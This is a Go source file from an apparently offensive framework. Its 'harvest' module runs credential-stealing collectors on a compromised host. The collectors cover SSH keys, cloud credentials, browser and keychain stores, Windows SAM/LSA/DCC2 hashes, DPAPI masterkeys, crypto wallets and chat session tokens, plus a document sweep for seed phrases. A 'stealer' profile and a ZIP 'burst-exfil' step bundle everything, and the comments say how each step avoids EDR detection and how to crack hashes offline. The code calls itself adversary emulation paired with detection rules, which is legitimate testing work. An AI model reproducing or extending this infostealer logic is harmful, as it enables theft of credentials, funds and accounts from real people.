// Package harvest performs passive, local credential/secret collection on the
// host the rascal runs on. It is the "Modul J" companion to pkg/lateral: where
// lateral discovers and reaches other hosts, harvest gathers the material that
// makes lateral movement possible.
//
// Two design principles, mirrored from the rest of the framework:
//
//   - Quiet by default. The always-on collectors (ssh, history, env, cloud) only
//     read files that already sit in the user's home directory and read process
//     environment — no decryption, no privileged APIs, no network. The loud
//     collectors (browser, registry) are strictly opt-in and each raises an
//     explicit OpSec warning in the Result.
//
//   - Redacted by default. Findings always carry a masked Preview that is safe to
//     look at; the full secret material is only attached (Finding.Value) when the
//     caller passes Full. Even the loud browser collector does not decrypt on the
//     host — it locates the encrypted stores and (with Full) exfiltrates the raw
//     bytes for offline decryption, avoiding the EDR-visible DPAPI/Keychain calls.
package harvest

import "context"

// Collector name labels (also the Finding.Collector value).
const (
	CollectorSSH      = "ssh"
	CollectorHistory  = "history"
	CollectorEnv      = "env"
	CollectorCloud    = "cloud"
	CollectorBrowser  = "browser"
	CollectorRegistry = "registry"
	CollectorKeychain = "keychain"
	CollectorSecrets  = "secrets" // SILPH SAM/LSA/DCC2 (Windows, SYSTEM-context)
	CollectorDPAPI    = "dpapi"   // Windows DPAPI artifacts (masterkeys/creds/vault), locate-only
	// Commodity-infostealer TTP-emulation collectors (enabled together by the
	// "stealer" profile). Each is LOCATE + exfil-for-offline — no on-host decrypt.
	CollectorWallets   = "wallets"   // crypto-wallet sweep (T1005/T1552.001)
	CollectorTokens    = "tokens"    // chat/app session-token grab (T1528/T1539)
	CollectorFileSweep = "filesweep" // targeted document sweep + burst archive (T1005/T1074.001/T1560.001)
)

// Options controls a harvest run.
type Options struct {
	// Full attaches the complete secret material (Finding.Value) instead of only
	// a redacted preview. This puts cleartext secrets on the wire and in the
	// controller's memory — see the OpSec warning emitted when it is set.
	Full bool
	// Browser enables the loud, opt-in browser credential-store collector.
	Browser bool
	// Registry enables the loud, opt-in Windows registry credential collector.
	Registry bool
	// Keychain enables the loud, opt-in macOS keychain collector (locate-only /
	// exfil-for-offline-decrypt; no on-host Security-framework calls).
	Keychain bool
	// SAM enables SILPH per-user NT-hash extraction from the live SAM hive
	// (Windows, SYSTEM-context). Loud: EDR maps SAM reads to T1003.002.
	SAM bool
	// LSA enables SILPH LSA-secrets extraction (SECURITY\Policy\Secrets;
	// Windows, SYSTEM-context). T1003.004.
	LSA bool
	// DCC2 enables SILPH domain-cached-credential (MSCacheV2) extraction from
	// SECURITY\Cache, formatted for hashcat -m 2100 (Windows, SYSTEM). T1003.005.
	DCC2 bool
	// DPAPI enables the Windows DPAPI artifact collector: it LOCATES (and with
	// Full exfiltrates) user/machine masterkeys, Credential Manager files, Vault
	// stores, CREDHIST and Wi-Fi profiles for OFFLINE decryption with the
	// controller `dpapi` command — no on-host CryptUnprotectData. T1555.003/004.
	DPAPI bool

	// --- Commodity-infostealer TTP emulation (adversary-emulation / purple-team) ---

	// Wallets enables the crypto-wallet sweep (browser-extension + desktop
	// wallets; locate + exfil-for-offline). T1005/T1552.001.
	Wallets bool
	// Tokens enables the chat/app session-token grab (Discord/Slack/Telegram/
	// Signal stores; locate + exfil-for-offline). T1528/T1539.
	Tokens bool
	// Files enables the targeted document sweep (Desktop/Documents/Downloads for
	// seed phrases / KeePass vaults / key material). T1005/T1074.001.
	Files bool
	// Bundle folds every Full-exfiltrated artifact into ONE in-memory ZIP — the
	// "burst-exfil" grab-and-go choreography. Requires Full. T1074.001/T1560.001.
	Bundle bool
	// Stealer is the profile toggle: it turns on Browser+Wallets+Tokens+Files to
	// emulate a commodity infostealer's collection sweep in one run.
	Stealer bool
}

// Finding is one harvested secret artifact.
type Finding struct {
	Collector string `json:"collector"`           // which collector produced it
	Type      string `json:"type"`                // e.g. "ssh_private_key", "aws_credentials"
	Path      string `json:"path,omitempty"`      // source file, if any
	Encrypted bool   `json:"encrypted,omitempty"` // material is encrypted (e.g. passphrase-protected key)
	Preview   string `json:"preview,omitempty"`   // always-safe, redacted snippet
	Detail    string `json:"detail,omitempty"`    // human-readable note (never the secret)
	Value     string `json:"value,omitempty"`     // full material — populated only when Options.Full
}

// Result is the aggregate outcome of a harvest run.
type Result struct {
	Findings []Finding `json:"findings"`
	Warnings []string  `json:"warnings,omitempty"` // OpSec cautions triggered by the chosen options
	Errors   []string  `json:"errors,omitempty"`   // non-fatal per-collector errors
	Full     bool      `json:"full"`               // whether full material was included
}

// Collect runs the enabled collectors and returns their aggregate findings.
// It never returns an error: a collector that fails contributes to Result.Errors
// so a single unreadable path does not abort the whole run.
func Collect(ctx context.Context, opt Options) Result {
	res := Result{Full: opt.Full}

	run := func(name string, fn func(context.Context, Options) ([]Finding, error)) {
		f, err := fn(ctx, opt)
		if err != nil {
			res.Errors = append(res.Errors, name+": "+err.Error())
		}
		res.Findings = append(res.Findings, f...)
	}

	// The "stealer" profile emulates a commodity infostealer's collection sweep:
	// browser stores + crypto wallets + chat/app tokens + a targeted file-sweep,
	// all in one run. It is a purple-team ADVERSARY-EMULATION aid, not a stealer —
	// every stage stays LOCATE + exfil-for-offline (no on-host decryption) and is
	// paired with detection/sigma/infostealer_*.yml so defenders can tune on it.
	if opt.Stealer {
		opt.Browser, opt.Wallets, opt.Tokens, opt.Files = true, true, true, true
		res.Warnings = append(res.Warnings,
			"stealer profile: emulates commodity-infostealer collection (browser/wallets/tokens/file-sweep) in ONE loud run — HIGH aggregate signal (multiple credential stores touched in quick succession is itself a tell). Adversary-emulation only; stores are LOCATED and exfiltrated encrypted for OFFLINE analysis (no on-host decrypt). Paired detections: detection/sigma/infostealer_*.yml.")
	}

	// Quiet file-core — always on.
	run(CollectorSSH, collectSSH)
	run(CollectorHistory, collectHistory)
	run(CollectorEnv, collectEnv)
	run(CollectorCloud, collectCloud)

	// Loud, opt-in collectors. Each announces its OpSec cost up front.
	if opt.Browser {
		res.Warnings = append(res.Warnings,
			"browser: reading browser credential stores is EDR-visible; stores are exfiltrated encrypted for OFFLINE decryption (no on-host DPAPI/Keychain calls). Run when the browser is closed to avoid locked-DB anomalies.")
		run(CollectorBrowser, collectBrowser)
	}
	if opt.Registry {
		res.Warnings = append(res.Warnings,
			"registry: Windows registry credential access is monitored; only user-readable locations are read (autologon/PuTTY/VNC). Deeper SAM/LSA extraction needs SYSTEM and is intentionally out of scope.")
		run(CollectorRegistry, collectRegistry)
	}
	if opt.Keychain {
		res.Warnings = append(res.Warnings,
			"keychain (macOS): keychain DB files are LOCATED and (with full) exfiltrated encrypted for OFFLINE decryption — NO on-host `security dump-keychain`/SecKeychain calls (those are EDR-visible and pop per-item consent prompts). Decryption needs the user's login/keychain password. On non-macOS this collector is a no-op.")
		run(CollectorKeychain, collectKeychain)
	}

	// Commodity-infostealer TTP-emulation collectors. Each locates the store and
	// (with Full) exfiltrates raw bytes for offline analysis — no on-host decrypt.
	if opt.Wallets {
		res.Warnings = append(res.Warnings,
			"wallets: crypto-wallet stores (browser-extension vaults + desktop wallets) are LOCATED and exfiltrated encrypted for OFFLINE analysis — no wallet-daemon/keystore-unlock calls, no seed-phrase memory scrape. Decryption needs the wallet password/seed.")
		run(CollectorWallets, collectWallets)
	}
	if opt.Tokens {
		res.Warnings = append(res.Warnings,
			"tokens: chat/app session-token stores (Discord/Slack/Telegram/Signal) are LOCATED and exfiltrated encrypted for OFFLINE decryption — no on-host DPAPI/Keychain unwrap, no token memory scrape. A stolen session token bypasses MFA until revoked (T1539/T1528).")
		run(CollectorTokens, collectTokens)
	}
	if opt.Files {
		res.Warnings = append(res.Warnings,
			"files: targeted sweep of Desktop/Documents/Downloads for high-value document names (seed phrases, KeePass vaults, key material, VPN profiles). Scope-bounded (≤200 hits, ≤4 dirs deep); locate + redacted preview by default, small files exfiltrated only with full.")
		run(CollectorFileSweep, collectFileSweep)
	}

	// DPAPI artifact collector. Locate-only by default; with Full it exfiltrates
	// the encrypted files for offline decryption (no on-host DPAPI calls).
	if opt.DPAPI {
		res.Warnings = append(res.Warnings,
			"dpapi: masterkey/credential/vault/CREDHIST/Wi-Fi artifacts are LOCATED and (with full) exfiltrated ENCRYPTED for OFFLINE decryption with the controller `dpapi` command — NO on-host CryptUnprotectData (that is EDR-visible and can't touch other users' contexts anyway). User masterkeys unlock with the account password/NT-hash or the AD domain-backup key; machine masterkeys need the DPAPI_SYSTEM LSA secret (SYSTEM). Windows-only; a no-op elsewhere.")
		run(CollectorDPAPI, collectDPAPI)
	}

	// SILPH SAM/LSA/DCC2 — the loudest, most privileged collector. Windows-only
	// and SYSTEM-context; self-disables (with an explanatory finding) elsewhere.
	if opt.SAM || opt.LSA || opt.DCC2 {
		res.Warnings = append(res.Warnings,
			"secrets (SILPH): reading SAM/SECURITY hives is a HIGH-signal, SYSTEM-privileged action (EDR maps it to T1003.002/004/005). Recovered NT hashes / DCC2 records still require OFFLINE cracking (hashcat -m 1000 / -m 2100). Live acquisition is Windows-only; on other hosts the offline decryptors remain available for captured hives.")
		run(CollectorSecrets, collectSecrets)
	}

	// Full material changes the risk profile regardless of collector.
	if opt.Full {
		res.Warnings = append(res.Warnings,
			"full: raw secret material is included in this response — cleartext over the wire (transport-encrypted, but decrypted at both ends) and resident in controller memory/scrollback.")
	}

	// Burst-exfil choreography: fold every exfiltrated artifact into ONE archive.
	// Only meaningful with Full (nothing carries raw bytes otherwise).
	if opt.Bundle {
		if !opt.Full {
			res.Warnings = append(res.Warnings,
				"bundle: requested without full — there is nothing to archive (findings carry only redacted previews). Add full to produce the grab-and-go bundle.")
		} else {
			updated, bundle := bundleFindings(res.Findings)
			res.Findings = updated
			if bundle != nil {
				res.Findings = append(res.Findings, *bundle)
				res.Warnings = append(res.Warnings,
					"bundle: all exfiltrated artifacts were archived into a single stealer_bundle ZIP (T1074.001 staging + T1560.001 archive-via-library) — the single-outbound-burst pattern. Per-file bytes now live only inside that archive.")
			}
		}
	}

	return res
}
